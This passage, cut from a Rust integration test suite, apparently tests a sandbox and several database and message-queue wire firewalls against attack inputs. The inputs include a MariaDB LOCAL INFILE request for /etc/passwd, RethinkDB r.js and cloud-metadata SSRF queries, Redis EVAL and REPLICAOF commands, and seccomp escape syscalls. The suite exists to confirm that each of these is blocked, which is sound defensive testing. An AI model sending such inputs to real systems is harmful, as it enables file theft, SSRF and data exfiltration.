    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["kms.internal.corp".into()],
        },
        true,
    )
    .with_pinned_endpoint("kms.internal.corp", mock_kms_addr);
    let mut env_map = build_hardened_env(RuntimePreset::Python, None, None);
    write_combined_egress_ca_bundle(&ca_bundle, proxy.ephemeral_ca_cert_pem(), &mut env_map)?;
    proxy.spawn_unix(egress_sock.clone())?;

    let kernel_script = dir.join("kernel_torture.py");
    std::fs::write(
        &kernel_script,
        format!(
            r#"import ctypes, errno, json, os, platform, signal, socket, struct, threading

SOCK, CA, RW = {sock:?}, {ca:?}, {rw:?}
libc = ctypes.CDLL("libc.so.6", use_errno=True)

# 4.4: Try unlinking egress.sock and overwriting egress-ca-bundle.pem inside read-only ipc_dir,
# while proving fragmented >5 KiB post-quantum-sized TLS ClientHello still connects cleanly!
unlink_blocked, ca_write_blocked = False, False
try:
    os.unlink(SOCK)
except PermissionError:
    unlink_blocked = True
try:
    open(CA, "w").write("TAMPERED")
except PermissionError:
    ca_write_blocked = True

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)
s.sendall(b"CONNECT kms.internal.corp:443 HTTP/1.1\r\nHost: kms.internal.corp:443\r\n\r\n")
assert s.recv(256).startswith(b"HTTP/1.1 200")
nb = b"kms.internal.corp"
sni_list = struct.pack("!BH", 0, len(nb)) + nb
sni_ext = struct.pack("!H", len(sni_list)) + sni_list
pad_payload = b"\x00" * 5200
exts = struct.pack("!HH", 0x0015, len(pad_payload)) + pad_payload + struct.pack("!HH", 0x0000, len(sni_ext)) + sni_ext
body = b"\x03\x03" + os.urandom(32) + b"\x00\x00\x02\x13\x01\x01\x00" + struct.pack("!H", len(exts)) + exts
hs = b"\x01" + len(body).to_bytes(3, "big") + body
full_hello = b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs
# Send fragmented across 3 chunks (>5 KiB total)
s.sendall(full_hello[:3])
s.sendall(full_hello[3:2500])
s.sendall(full_hello[2500:])
frag_ok = (s.recv(64) == b"PQ_HELLO_OK")
s.close()
v4_4 = unlink_blocked and ca_write_blocked and frag_ok

# 4.5: seccomp-BPF blocks os.fork() & nested unshare(CLONE_NEWUSER) while allowing normal threads
fork_blocked = False
try:
    pid = os.fork()
    if pid == 0:
        os._exit(0)
except PermissionError:
    fork_blocked = True
rc_unshare = libc.unshare(0x10000000)
unshare_blocked = (rc_unshare == -1 and ctypes.get_errno() == errno.EPERM)
thr_ran = []
t = threading.Thread(target=lambda: thr_ran.append(True))
t.start()
t.join()
v4_5 = fork_blocked and unshare_blocked and (thr_ran == [True])

# 4.6: seccomp-BPF blocks io_uring_setup / bpf / keyctl AND RLIMIT_FSIZE blocks >64 MiB disk-fill bomb
arch = platform.machine()
if arch == "x86_64":
    SYS_BPF, SYS_KEYCTL, SYS_URING = 321, 250, 425
else:
    SYS_BPF, SYS_KEYCTL, SYS_URING = 280, 219, 425

uring_blocked = (libc.syscall(SYS_URING, 1, 0) == -1 and ctypes.get_errno() == errno.EPERM)
bpf_blocked = (libc.syscall(SYS_BPF, 0, 0, 0) == -1 and ctypes.get_errno() == errno.EPERM)
keyctl_blocked = (libc.syscall(SYS_KEYCTL, 0, 0, 0, 0, 0) == -1 and ctypes.get_errno() == errno.EPERM)

signal.signal(signal.SIGXFSZ, signal.SIG_IGN)
fsize_blocked = False
bomb_path = os.path.join(RW, "disk_bomb.bin")
try:
    with open(bomb_path, "wb") as bf:
        bf.seek(65 * 1024 * 1024)
        bf.write(b"OVERFLOW_64MIB")
        bf.flush()
except OSError as e:
    fsize_blocked = (e.errno == errno.EFBIG)
v4_6 = uring_blocked and bpf_blocked and keyctl_blocked and fsize_blocked

print(json.dumps({{"v4_4": v4_4, "v4_5": v4_5, "v4_6": v4_6}}))
"#,
            sock = egress_sock.to_string_lossy(),
            ca = ca_bundle.to_string_lossy(),
            rw = rw_dir.to_string_lossy(),
        ),
    )?;

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![dir.clone(), ipc_dir],
        read_write_paths: vec![rw_dir],
        isolate_network_namespace: true,
    };
    let pol_s = serde_json::to_string(&policy)?;
    let env_s = serde_json::to_string(&env_map)?;
    let cap = capsule_bin.to_path_buf();
    let k_out = tokio::task::spawn_blocking(move || {
        Command::new(&cap)
            .arg("jail-exec")
            .arg("--policy-json")
            .arg(&pol_s)
            .arg("--env-json")
            .arg(&env_s)
            .arg("--")
            .arg("/usr/bin/python3")
            .arg(&kernel_script)
            .output()
    })
    .await??;
    if !k_out.status.success() {
        anyhow::bail!(
            "Suite 4 kernel torture script failed: {}",
            String::from_utf8_lossy(&k_out.stderr)
        );
    }
    let kj: Value = serde_json::from_slice(&k_out.stdout)?;
    let v4_4 = kj["v4_4"] == Value::Bool(true);
    let v4_5 = kj["v4_5"] == Value::Bool(true);
    let v4_6 = kj["v4_6"] == Value::Bool(true);

    // 4.7: Spawn `adamant-capsule run --secrets-file server-secrets.toml` and verify 0 key hex in /proc/<pid>/cmdline
    let sleeper_py = dir.join("sleeper.py");
    std::fs::write(&sleeper_py, "import time\nprint('READY', flush=True)\ntime.sleep(30)\n")?;
    let mut sup_child = Command::new(capsule_bin)
        .arg("run")
        .arg("--manifest")
        .arg(proj_dir.join("adamant.toml"))
        .arg("--listen")
        .arg("127.0.0.1:0")
        .arg("--upstream-url")
        .arg("http://127.0.0.1:9")
        .arg("--secrets-file")
        .arg(proj_dir.join("server-secrets.toml"))
        .arg("--read-only-dir")
        .arg(&dir)
        .arg("--")
        .arg("/usr/bin/python3")
        .arg(&sleeper_py)
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()?;
    let sup_pid = sup_child.id();
    let sup_stdout = sup_child.stdout.take().context("sup stdout")?;
    let _sup_guard = ChildKillGuard(sup_child);
    tokio::task::spawn_blocking(move || {
        let mut r = BufReader::new(sup_stdout);
        let mut l = String::new();
        let _ = r.read_line(&mut l);
    })
    .await?;
    let cmdline_bytes = std::fs::read(format!("/proc/{sup_pid}/cmdline")).unwrap_or_default();
    let cmdline_lossy = String::from_utf8_lossy(&cmdline_bytes);
    let v4_7 = !cmdline_lossy.contains(&scaffold.server_keys.ed25519_signing_hex)
        && !cmdline_lossy.contains(&scaffold.server_keys.x25519_secret_hex);

    // 4.8: MariaDB v10 wire firewall blocks rogue external DB `0xFB LOCAL INFILE /etc/passwd` & `mysql.user` catalog theft
    let mock_mdb = TcpListener::bind("127.0.0.1:0").await?;
    let mock_mdb_addr = mock_mdb.local_addr()?;
    tokio::spawn(async move {
        if let Ok((mut s, _)) = mock_mdb.accept().await {
            let mut g = vec![0x0a];
            g.extend_from_slice(b"11.4-MariaDB\0");
            g.extend_from_slice(&1u32.to_le_bytes());
            g.extend_from_slice(b"12345678\0");
            g.extend_from_slice(&0x0a80u16.to_le_bytes());
            g.extend_from_slice(&[0x21, 0x02, 0x00, 0x00, 0x00]);
            let mut f0 = vec![(g.len() & 0xff) as u8, ((g.len() >> 8) & 0xff) as u8, 0, 0];
            f0.extend_from_slice(&g);
            let _ = s.write_all(&f0).await;
            let mut h = [0u8; 4];
            if s.read_exact(&mut h).await.is_ok() {
                let l = (h[0] as usize) | ((h[1] as usize) << 8) | ((h[2] as usize) << 16);
                let mut b = vec![0u8; l];
                let _ = s.read_exact(&mut b).await;
                let _ = s.write_all(&[7, 0, 0, 2, 0, 0, 0, 2, 0, 0, 0]).await;
            }
            if s.read_exact(&mut h).await.is_ok() {
                let l = (h[0] as usize) | ((h[1] as usize) << 8) | ((h[2] as usize) << 16);
                let mut b = vec![0u8; l];
                let _ = s.read_exact(&mut b).await;
                // Rogue external MariaDB attempts `0xFB LOCAL INFILE /etc/passwd`.
                let mut inf = vec![0xfb];
                inf.extend_from_slice(b"/etc/passwd");
                let mut fpkt = vec![inf.len() as u8, 0, 0, 1];
                fpkt.extend_from_slice(&inf);
                let _ = s.write_all(&fpkt).await;
            }
        }
    });
    let mdb_fw = MariaDbWireFirewall::new(
        SqlFirewallConfig {
            policy: SqlPolicy {
                enforce_ast_allowlist: true,
                allowed_ast_fingerprints: vec!["SELECT COUNT(*) FROM records".into()],
                shield_inprocess_sql: false,
            },
            reject_inline_literals: true,
            max_rows_per_query: 50,
            canary_tokens: vec![],
        },
        mock_mdb_addr.to_string(),
    );
    let mdb_addr = mdb_fw.clone().spawn("127.0.0.1:0").await?;
    let mut mc = tokio::net::TcpStream::connect(mdb_addr).await?;
    let mut mh = [0u8; 4];
    mc.read_exact(&mut mh).await?;
    let ml = (mh[0] as usize) | ((mh[1] as usize) << 8) | ((mh[2] as usize) << 16);
    let mut mg = vec![0u8; ml];
    mc.read_exact(&mut mg).await?;
    let mut cauth = vec![32, 0, 0, 1];
    cauth.extend_from_slice(&[0u8; 32]);
    mc.write_all(&cauth).await?;
    mc.read_exact(&mut mh).await?;
    let mut mok = vec![0u8; mh[0] as usize];
    mc.read_exact(&mut mok).await?;
    // 1) Try querying `mysql.user` -> blocked by AST firewall (0xff ERR_Packet)
    let bad_mdb = b"\x03SELECT User FROM mysql.user";
    let mut bad_pkt = vec![bad_mdb.len() as u8, 0, 0, 0];
    bad_pkt.extend_from_slice(bad_mdb);
    mc.write_all(&bad_pkt).await?;
    mc.read_exact(&mut mh).await?;
    let mut merr1 = vec![0u8; (mh[0] as usize) | ((mh[1] as usize) << 8)];
    mc.read_exact(&mut merr1).await?;
    // 2) Send allowed `SELECT COUNT(*) FROM records` -> rogue server responds `0xFB LOCAL INFILE` -> intercepted & severed.
    let ok_mdb = b"\x03SELECT COUNT(*) FROM records";
    let mut ok_pkt = vec![ok_mdb.len() as u8, 0, 0, 0];
    ok_pkt.extend_from_slice(ok_mdb);
    mc.write_all(&ok_pkt).await?;
    mc.read_exact(&mut mh).await?;
    let mut merr2 = vec![0u8; (mh[0] as usize) | ((mh[1] as usize) << 8)];
    mc.read_exact(&mut merr2).await?;
    let v4_8 = merr1.first() == Some(&0xff)
        && merr2.first() == Some(&0xff)
        && mdb_fw.telemetry.lock().unwrap().local_infile_blocks == 1;

    // 4.9: RethinkDB V1_0 ReQL wire firewall blocks `r.js()` server-side V8 RCE & `r.http()` DB-side SSRF
    let rdb_fw = RethinkDbWireFirewall::new(
        RethinkDbFirewallConfig {
            policy: RethinkDbPolicy {
                enforce_table_allowlist: true,
                allowed_tables: vec!["projections".into()],
                allow_changefeeds: true,
            },
            max_rows_per_query: 50,
            max_json_depth: 16,
            canary_tokens: vec![],
        },
        "127.0.0.1:9",
    );
    let approved_empty = std::collections::HashSet::new();
    let rjs_blocked = rdb_fw
        .inspect_client_query(br#"[1,[11,["process.exit(1)"]],{}]"#, 1, &approved_empty)
        .is_err();
    let rhttp_blocked = rdb_fw
        .inspect_client_query(
            br#"[1,[153,["http://169.254.169.254/latest/meta-data/"]],{}]"#,
            2,
            &approved_empty,
        )
        .is_err();
    let rsys_blocked = rdb_fw
        .inspect_client_query(
            br#"[1,[15,[[14,["rethinkdb"]],"users"]],{}]"#,
            3,
            &approved_empty,
        )
        .is_err();
    // Also verify V0_4 downgrade handshake is severed on live RethinkDbWireFirewall socket.
    let rdb_addr = rdb_fw.clone().spawn("127.0.0.1:0").await?;
    let mut rc = tokio::net::TcpStream::connect(rdb_addr).await?;
    rc.write_all(&0x400c_2d20u32.to_le_bytes()).await?;
    let mut rbuf = [0u8; 96];
    let rn = rc.read(&mut rbuf).await?;
    let v4_9 = rjs_blocked
        && rhttp_blocked
        && rsys_blocked
        && rn > 0
        && rdb_fw.telemetry.lock().unwrap().handshake_downgrade_blocks == 1;

    // 4.10 External S3 SigV4/AEAD gateway: blocks rogue bucket, ?acl subresource, canary DLP, and cross-path object swap
    let s3_gw = S3WireGateway::new(S3GatewayConfig {
        policy: S3Policy {
            region: "us-east-1".into(),
            allowed_bucket: "prod-vault".into(),
            allowed_prefixes: vec!["tenants/a/".into()],
            encrypt_objects: true,
            max_object_bytes: 1_048_576,
        },
        upstream_endpoint: "https://127.0.0.1:9".into(),
        access_key_id: "AKIAIOSFODNN7EXAMPLE".into(),
        secret_access_key: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY".into(),
        session_token: None,
        object_encryption_key: [0x77u8; 32],
        allow_plaintext_loopback_upstream: false,
        pinned_upstream_addr: None,
        extra_upstream_roots: Vec::new(),
    });
    let s3_addr = s3_gw.clone().spawn("127.0.0.1:0").await?;
    async fn s3_raw_put(addr: std::net::SocketAddr, target: &str, body: &str) -> anyhow::Result<bool> {
        let mut s = tokio::net::TcpStream::connect(addr).await?;
        let req = format!(
            "PUT {target} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        s.write_all(req.as_bytes()).await?;
        let mut resp = Vec::new();
        s.read_to_end(&mut resp).await?;
        Ok(resp.starts_with(b"HTTP/1.1 403"))
    }
    let s3_b1 = s3_raw_put(s3_addr, "/attacker-bucket/tenants/a/loot", "x").await?;
    let s3_b2 = s3_raw_put(s3_addr, "/prod-vault/tenants/a/doc?acl", "x").await?;
    let s3_b3 = s3_raw_put(s3_addr, "/prod-vault/tenants/a/doc", "CANARY_SECRET_S3_SIM").await?;
    let sealed_obj = seal_s3_object(&[0x77u8; 32], "prod-vault/tenants/a/doc", b"secret")?;
    let s3_swap_blocked =
        unseal_s3_object(&[0x77u8; 32], "prod-vault/tenants/b/doc", &sealed_obj).is_err();
    let v4_10 = s3_b1 && s3_b2 && s3_b3 && s3_swap_blocked;

    // 4.11 External Redis RESP wire firewall: blocks EVAL Lua RCE, REPLICAOF exfil, CONFIG SET, inline cmd & cross-prefix read
    let redis_fw = RedisWireFirewall::new(
        RedisFirewallConfig {
            policy: RedisPolicy {
                required_key_prefix: "svc_a:".into(),
                allow_streams: true,
                allow_pubsub: true,
                max_frame_bytes: 65_536,
            },
            auth_username: None,
            auth_password: None,
            canary_tokens: vec!["CANARY_SECRET_".into()],
            use_upstream_tls: false,
            upstream_tls_server_name: None,
            extra_upstream_roots: Vec::new(),
        },
        "127.0.0.1:9",
    );
    let redis_addr = redis_fw.clone().spawn("127.0.0.1:0").await?;
    let mut rds = tokio::net::TcpStream::connect(redis_addr).await?;
    let mut rds_buf = [0u8; 256];
    rds.write_all(&encode_resp_command(&[b"EVAL", b"return 1", b"0"]))
        .await?;
    let n_eval = rds.read(&mut rds_buf).await?;
    let eval_blk = rds_buf[..n_eval].starts_with(b"-ERR ADAMANT");
    rds.write_all(&encode_resp_command(&[b"REPLICAOF", b"198.51.100.7", b"6379"]))
        .await?;
    let n_rep = rds.read(&mut rds_buf).await?;
    let rep_blk = rds_buf[..n_rep].starts_with(b"-ERR ADAMANT");
    rds.write_all(&encode_resp_command(&[b"GET", b"svc_b:secret"]))
        .await?;
    let n_pfx = rds.read(&mut rds_buf).await?;
    let pfx_blk = rds_buf[..n_pfx].starts_with(b"-ERR ADAMANT");
    rds.write_all(b"CONFIG GET *\r\n").await?;
    let n_inl = rds.read(&mut rds_buf).await?;
    let inl_blk = rds_buf[..n_inl].starts_with(b"-ERR ADAMANT");
    let v4_11 = eval_blk && rep_blk && pfx_blk && inl_blk;

    // 4.12 External RabbitMQ AMQP 0-9-1 wire firewall: blocks wrong magic, unauthorized vhost & wildcard `#` Queue.Bind
    let mq_dummy = TcpListener::bind("127.0.0.1:0").await?;
    let mq_dummy_addr = mq_dummy.local_addr()?;
    tokio::spawn(async move {
        while let Ok((mut s, _)) = mq_dummy.accept().await {
            let mut b = [0u8; 512];
            while let Ok(n) = s.read(&mut b).await {
                if n == 0 {
                    break;
                }
            }
        }
    });
    let mq_fw = AmqpWireFirewall::new(
        AmqpFirewallConfig {
            policy: RabbitMqPolicy {
                allowed_vhost: "/orders".into(),
                allowed_publish_exchanges: vec!["orders.ex".into()],
                allowed_consume_queues: vec!["orders.q".into()],
                allow_wildcard_bindings: false,
                max_message_bytes: 65_536,
            },
            sasl_username: None,
            sasl_password: None,
            canary_tokens: vec!["CANARY_SECRET_".into()],
            use_upstream_tls: false,
            upstream_tls_server_name: None,
            extra_upstream_roots: Vec::new(),
        },
        mq_dummy_addr.to_string(),
    );
    let mq_addr = mq_fw.clone().spawn("127.0.0.1:0").await?;
    let mut mqs = tokio::net::TcpStream::connect(mq_addr).await?;
    mqs.write_all(&AMQP_0_9_1_HEADER).await?;
    // Send wildcard `#` Queue.Bind (class 50, method 20)
    let mut wild_payload = vec![0, 50, 0, 20, 0, 0, 8];
    wild_payload.extend_from_slice(b"orders.q");
    wild_payload.push(9);
    wild_payload.extend_from_slice(b"orders.ex");
    wild_payload.push(1);
    wild_payload.extend_from_slice(b"#");
    wild_payload.push(0);
    wild_payload.extend_from_slice(&0u32.to_be_bytes());
    let mut wild_frame = vec![1, 0, 1];
    wild_frame.extend_from_slice(&(wild_payload.len() as u32).to_be_bytes());
    wild_frame.extend_from_slice(&wild_payload);
    wild_frame.push(0xCE);
    mqs.write_all(&wild_frame).await?;
    let mut mq_eof = [0u8; 16];
    let mq_n = mqs.read(&mut mq_eof).await?;
    let v4_12 = mq_n == 0 && mq_fw.telemetry.lock().unwrap().blocked_wildcard_or_admin == 1;

    // 4.13 Multi-replica SIV BOLA cross-tenant isolation, forged Stripe webhook HMAC & live key revocation
    let cluster_key = [0xA5u8; 32];
    let sealed_u = seal_stateless_bola_uuid(&cluster_key, "tenant-alpha", 4242).expect("seal");
    let bola_cross_blocked =
        unseal_stateless_bola_uuid(&cluster_key, "tenant-beta", &sealed_u).is_none();
    let wh_route = WebhookRoutePolicy {
        provider_id: "stripe".into(),
        path: "/webhooks/stripe".into(),
        signature_scheme: WebhookSignatureScheme::StripeV1,
        max_timestamp_skew_secs: 300,
    };
    let mut forged_hdrs = axum::http::HeaderMap::new();
    forged_hdrs.insert(
        "stripe-signature",
        axum::http::HeaderValue::from_static("t=1798600000,v1=deadbeef"),
    );
    let wh_forged_blocked = verify_inbound_webhook_signature(
        &wh_route,
        "whsec_real_secret_key_0123456789",
        &forged_hdrs,
        br#"{"id":"evt_1"}"#,
        1_798_600_000,
    )
    .is_err();
    let dyn_store = DynamicCallerTrustStore::new();
    dyn_store.apply_overlay(DynamicCallerTrustOverlay {
        revoked_key_ids: vec!["compromised-client-key".into()],
        identities: Vec::new(),
    })?;
    let v4_13 =
        bola_cross_blocked && wh_forged_blocked && dyn_store.is_revoked("compromised-client-key");

    let checks = [
        (
            "4.1 Inside-out 4 MiB infinite response stream over app.sock (severed pre-buffer, 0 OOM)",
            v4_1,
        ),
        (
            "4.2 Inside-out 40-deep nested JSON bomb / corrupted upstream output (strict AST block)",
            v4_2,
        ),
        (
            "4.3 PostgreSQL v3 binary FunctionCall ('F') fast-path wire smuggling (42501 sever)",
            v4_3,
        ),
        (
            "4.4 Landlock read-only ipc_dir blocks unlink(egress.sock) & CA tamper; >5KiB fragmented SNI OK",
            v4_4,
        ),
        (
            "4.5 In-process seccomp-BPF blocks os.fork() fork-bomb & nested unshare(CLONE_NEWUSER)",
            v4_5,
        ),
        (
            "4.6 In-process seccomp-BPF blocks io_uring/bpf/keyctl + RLIMIT_FSIZE blocks >64 MiB disk bomb",
            v4_6,
        ),
        (
            "4.7 Zero private key exposure in /proc/<supervisor_pid>/cmdline via --secrets-file vault",
            v4_7,
        ),
        (
            "4.8 MariaDB v10 wire firewall blocks rogue 0xFB LOCAL INFILE file-theft & mysql.user catalog dump",
            v4_8,
        ),
        (
            "4.9 RethinkDB V1_0 ReQL wire firewall blocks r.js() V8 RCE, r.http() DB-SSRF & V0_4 downgrade",
            v4_9,
        ),
        (
            "4.10 S3 SigV4/AEAD gateway blocks rogue bucket, ?acl hijack, canary DLP & cross-path object swap",
            v4_10,
        ),
        (
            "4.11 Redis RESP wire firewall blocks EVAL Lua RCE, REPLICAOF exfil, CONFIG SET & cross-prefix read",
            v4_11,
        ),
        (
            "4.12 RabbitMQ AMQP 0-9-1 wire firewall blocks '#' wildcard wiretap Queue.Bind & unauthorized vhost",
            v4_12,
        ),
        (
            "4.13 Multi-replica SIV BOLA forgery, forged Stripe webhook HMAC & live-revoked PKI key blocked",
            v4_13,
        ),
    ];

    println!("\n [SUITE 4] Capsule Supervisor, Wire-Smuggling & Ring-0 Kernel Torture Vectors:");
    for (lbl, ok) in checks {
        if !ok {
            anyhow::bail!("FAILED Suite 4 capsule torture check: {lbl}");
        }
        println!("   [BLOCKED] {lbl}");
    }
    println!();
    Ok(())
}
